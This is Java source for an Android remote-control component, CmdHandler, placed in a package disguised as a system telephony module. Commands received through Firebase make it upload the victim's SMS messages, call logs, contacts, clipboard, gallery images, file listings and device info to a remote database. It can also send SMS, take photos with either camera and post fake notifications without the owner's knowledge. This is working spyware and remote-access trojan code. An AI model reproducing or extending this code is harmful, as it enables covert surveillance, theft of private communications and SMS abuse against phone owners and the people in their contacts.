package com.android.system.telephony;

import android.app.*;
import android.content.*;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.hardware.camera2.CameraManager;
import android.media.*;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import android.content.pm.PackageManager;
import android.telephony.SmsManager;
import android.util.Base64;
import android.widget.Toast;
import com.google.firebase.database.DatabaseReference;
import java.io.*;
import java.util.*;

public class CmdHandler {
    public static void handle(Context c, String cmd, Map<String, Object> extra, String key) {
        DatabaseReference dev = Fb.dev(c);
        Map<String, Object> log = new HashMap<>();
        log.put("cmd", cmd);
        log.put("time", System.currentTimeMillis());
        try {
            switch (cmd) {
                case "ping": break;
                case "fetch_sms": fetchSms(c); break;
                case "fetch_calls": fetchCalls(c); break;
                case "fetch_contacts": fetchContacts(c); break;
                case "fetch_apps": fetchApps(c); break;
                case "fetch_clipboard": fetchClipboard(c); break;
                case "fetch_gallery": fetchGallery(c); break;
                case "fetch_files": fetchFiles(c, s(extra, "path", "/sdcard")); break;
                case "fetch_camera": break;
                case "fetch_device_info": dev.child("device_info").setValue(DeviceInfo.collect(c)); break;
                case "fetch_notifications": break;
                case "fetch_whatsapp": dev.child("whatsapp").removeValue(); break;
                case "sms_send": smsSend(c, s(extra, "number", ""), s(extra, "body", "")); break;
                case "camera_back": CameraHelper.capture(c, 0); break;
                case "camera_front": CameraHelper.capture(c, 1); break;
                case "vibrate": vibrate(c, s(extra, "intensity", "medium")); break;
                case "play_alert": playAlert(c, s(extra, "type", "ringtone")); break;
                case "play_sound": playSound(c, s(extra, "sound", "bell")); break;
                case "set_volume": setVolume(c, i(extra, "level", 50), s(extra, "stream", "music")); break;
                case "brightness": setBrightness(c, i(extra, "level", 50)); break;
                case "show_toast": showToast(c, s(extra, "title", "FIRST X"), s(extra, "message", "")); break;
                case "fake_notification": fakeNotif(c, s(extra, "title", ""), s(extra, "body", "")); break;
                case "set_wallpaper": setWallpaper(c, s(extra, "url", "")); break;
                case "torch_on": torch(c, true); break;
                case "torch_off": torch(c, false); break;
                case "set_ringtone": setTone(c, s(extra, "sound", "default"), true); break;
                case "set_sms_tone": setTone(c, s(extra, "sound", "default"), false); break;
                case "fs_cd": fetchFiles(c, s(extra, "path", "/sdcard")); break;
                case "start_service":
                case "restart_service":
                    c.startService(new Intent(c, MonSvc.class)); break;
                case "stop_service":
                    c.stopService(new Intent(c, MonSvc.class)); break;
                default: log.put("ok", false); log.put("error", "unknown"); break;
            }
            if (!log.containsKey("ok")) log.put("ok", true);
        } catch (Exception e) {
            log.put("ok", false);
            log.put("error", e.getMessage());
        }
        dev.child("command_log").child(key).setValue(log);
    }

    static String s(Map<String, Object> m, String k, String d) {
        Object v = m.get(k); return v == null ? d : v.toString();
    }
    static int i(Map<String, Object> m, String k, int d) {
        try { return Integer.parseInt(s(m, k, String.valueOf(d))); } catch (Exception e) { return d; }
    }

    static void fetchSms(Context c) {
        try {
            Cursor cur = c.getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC");
            if (cur == null) return;
            DatabaseReference ref = Fb.dev(c).child("sms");
            while (cur.moveToNext()) {
                long ts = cur.getLong(cur.getColumnIndexOrThrow("date"));
                Map<String, Object> v = new HashMap<>();
                v.put("from", cur.getString(cur.getColumnIndexOrThrow("address")));
                v.put("body", cur.getString(cur.getColumnIndexOrThrow("body")));
                v.put("time", ts);
                ref.child(String.valueOf(ts)).setValue(v);
            }
            cur.close();
        } catch (Exception ignored) {}
    }

    static void fetchCalls(Context c) {
        try {
            Cursor cur = c.getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
            if (cur == null) return;
            DatabaseReference ref = Fb.dev(c).child("calls");
            while (cur.moveToNext()) {
                long ts = cur.getLong(cur.getColumnIndexOrThrow(CallLog.Calls.DATE));
                int type = cur.getInt(cur.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                Map<String, Object> v = new HashMap<>();
                v.put("number", cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.NUMBER)));
                v.put("name", cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME)));
                v.put("type", type == CallLog.Calls.INCOMING_TYPE ? "incoming" :
                              type == CallLog.Calls.OUTGOING_TYPE ? "outgoing" : "missed");
                v.put("time", ts);
                ref.child(String.valueOf(ts)).setValue(v);
            }
            cur.close();
        } catch (Exception ignored) {}
    }

    static void fetchContacts(Context c) {
        try {
            Cursor cur = c.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cur == null) return;
            DatabaseReference ref = Fb.dev(c).child("contacts");
            int i = 0;
            while (cur.moveToNext()) {
                Map<String, Object> v = new HashMap<>();
                v.put("name", cur.getString(cur.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)));
                v.put("number", cur.getString(cur.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)));
                ref.child(String.valueOf(i++)).setValue(v);
            }
            cur.close();
        } catch (Exception ignored) {}
    }

    static void fetchApps(Context c) {
        try {
            PackageManager pm = c.getPackageManager();
            DatabaseReference ref = Fb.dev(c).child("apps");
            List<android.content.pm.ApplicationInfo> apps = pm.getInstalledApplications(0);
            int i = 0;
            for (android.content.pm.ApplicationInfo ai : apps) {
                Map<String, Object> v = new HashMap<>();
                v.put("package", ai.packageName);
                v.put("label", pm.getApplicationLabel(ai).toString());
                v.put("system", (ai.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0);
                ref.child(String.valueOf(i++)).setValue(v);
            }
        } catch (Exception ignored) {}
    }

    static void fetchClipboard(Context c) {
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            ClipData cd = cm.getPrimaryClip();
            if (cd != null && cd.getItemCount() > 0) {
                Fb.dev(c).child("clipboard").setValue(cd.getItemAt(0).coerceToText(c).toString());
            }
        } catch (Exception ignored) {}
    }

    static void fetchGallery(Context c) {
        try {
            Cursor cur = c.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, null, null, null, "date_added DESC LIMIT 60");
            if (cur == null) return;
            DatabaseReference ref = Fb.dev(c).child("gallery");
            while (cur.moveToNext()) {
                long id = cur.getLong(cur.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                String path = cur.getString(cur.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                long ts = cur.getLong(cur.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED));
                Map<String, Object> v = new HashMap<>();
                v.put("name", path.substring(path.lastIndexOf('/') + 1));
                v.put("type", "image");
                v.put("time", ts);
                try {
                    Bitmap bmp = MediaStore.Images.Media.getBitmap(c.getContentResolver(),
                        Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, String.valueOf(id)));
                    Bitmap small = Bitmap.createScaledBitmap(bmp, 240,
                        (int) (bmp.getHeight() * 240f / bmp.getWidth()), true);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    small.compress(Bitmap.CompressFormat.JPEG, 50, bos);
                    v.put("url", "data:image/jpeg;base64," + Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP));
                } catch (Exception ignored) {}
                ref.child(String.valueOf(ts)).setValue(v);
            }
            cur.close();
        } catch (Exception ignored) {}
    }

    static void fetchFiles(Context c, String path) {
        try {
            DatabaseReference ref = Fb.dev(c).child("files");
            ref.removeValue();
            File[] list = new File(path).listFiles();
            if (list == null) return;
            int i = 0;
            for (File f : list) {
                Map<String, Object> v = new HashMap<>();
                v.put("name", f.getName());
                v.put("type", f.isDirectory() ? "dir" : "file");
                v.put("size", f.length());
                ref.child(String.valueOf(i++)).setValue(v);
            }
        } catch (Exception ignored) {}
    }

    static void smsSend(Context c, String num, String body) {
        SmsManager.getDefault().sendTextMessage(num, null, body, null, null);
    }

    static void vibrate(Context c, String level) {
        Vibrator v = (Vibrator) c.getSystemService(Context.VIBRATOR_SERVICE);
        long ms = "light".equals(level) ? 200 : "heavy".equals(level) ? 1500 : 700;
        if (Build.VERSION.SDK_INT >= 26) v.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE));
        else v.vibrate(ms);
    }

    static void playAlert(Context c, String type) {
        int t = "alarm".equals(type) ? RingtoneManager.TYPE_ALARM
              : "notification".equals(type) ? RingtoneManager.TYPE_NOTIFICATION
              : RingtoneManager.TYPE_RINGTONE;
        Ringtone r = RingtoneManager.getRingtone(c, RingtoneManager.getDefaultUri(t));
        if (r != null) r.play();
    }

    static void playSound(Context c, String name) {
        int t = "chime".equals(name) || "beep".equals(name) || "click".equals(name) || "notification".equals(name)
              ? RingtoneManager.TYPE_NOTIFICATION
              : "alarm".equals(name) ? RingtoneManager.TYPE_ALARM
              : "error".equals(name) || "success".equals(name) ? RingtoneManager.TYPE_NOTIFICATION
              : RingtoneManager.TYPE_RINGTONE;
        Ringtone r = RingtoneManager.getRingtone(c, RingtoneManager.getDefaultUri(t));
        if (r != null) r.play();
    }

    static void setVolume(Context c, int level, String stream) {
        AudioManager am = (AudioManager) c.getSystemService(Context.AUDIO_SERVICE);
        int s = "ring".equals(stream) ? AudioManager.STREAM_RING
              : "alarm".equals(stream) ? AudioManager.STREAM_ALARM
              : AudioManager.STREAM_MUSIC;
        am.setStreamVolume(s, am.getStreamMaxVolume(s) * level / 100, 0);
    }

    static void setBrightness(Context c, int level) {
        try {
            if (Build.VERSION.SDK_INT >= 23 && !Settings.System.canWrite(c)) return;
            Settings.System.putInt(c.getContentResolver(), Settings.System.SCREEN_BRIGHTNESS, level * 255 / 100);
        } catch (Exception ignored) {}
    }

    static void showToast(Context c, String title, String msg) {
        new Handler(Looper.getMainLooper()).post(() -> Toast.makeText(c, title + "\n" + msg, Toast.LENGTH_LONG).show());
    }

    static void fakeNotif(Context c, String title, String body) {
        NotificationManager nm = (NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
            nm.createNotificationChannel(new NotificationChannel("fake", "Messages", NotificationManager.IMPORTANCE_DEFAULT));
        }
        Notification n = new Notification.Builder(c, "fake")
            .setSmallIcon(android.R.drawable.sym_def_app_icon)
            .setContentTitle(title)
            .setContentText(body)
            .setAutoCancel(true)
            .build();
        nm.notify((int) System.currentTimeMillis(), n);
    }

    static void setWallpaper(Context c, String url) {
        new Thread(() -> {
            try {
                Bitmap bmp = android.graphics.BitmapFactory.decodeStream(new java.net.URL(url).openStream());
                WallpaperManager.getInstance(c).setBitmap(bmp);
            } catch (Exception ignored) {}
        }).start();
    }

    static void torch(Context c, boolean on) {
        try {
            CameraManager cm = (CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
            cm.setTorchMode(cm.getCameraIdList()[0], on);
        } catch (Exception ignored) {}
    }

    static void setTone(Context c, String sound, boolean ringtone) {
        try {
            if (Build.VERSION.SDK_INT >= 23 && !Settings.System.canWrite(c)) return;
            int type = ringtone ? RingtoneManager.TYPE_RINGTONE : RingtoneManager.TYPE_NOTIFICATION;
            if ("none".equals(sound) || "silent".equals(sound)) {
                RingtoneManager.setActualDefaultRingtoneUri(c, type, null);
                return;
            }
            if ("default".equals(sound)) {
                RingtoneManager.setActualDefaultRingtoneUri(c, type, RingtoneManager.getDefaultUri(type));
                return;
            }
            RingtoneManager rm = new RingtoneManager(c);
            rm.setType(type);
            Cursor cur = rm.getCursor();
            while (cur.moveToNext()) {
                String title = cur.getString(RingtoneManager.TITLE_COLUMN_INDEX);
                if (title.toLowerCase().contains(sound.toLowerCase())) {
                    RingtoneManager.setActualDefaultRingtoneUri(c, type, rm.getRingtoneUri(cur.getPosition()));
                    break;
                }
            }
        } catch (Exception ignored) {}
    }
}
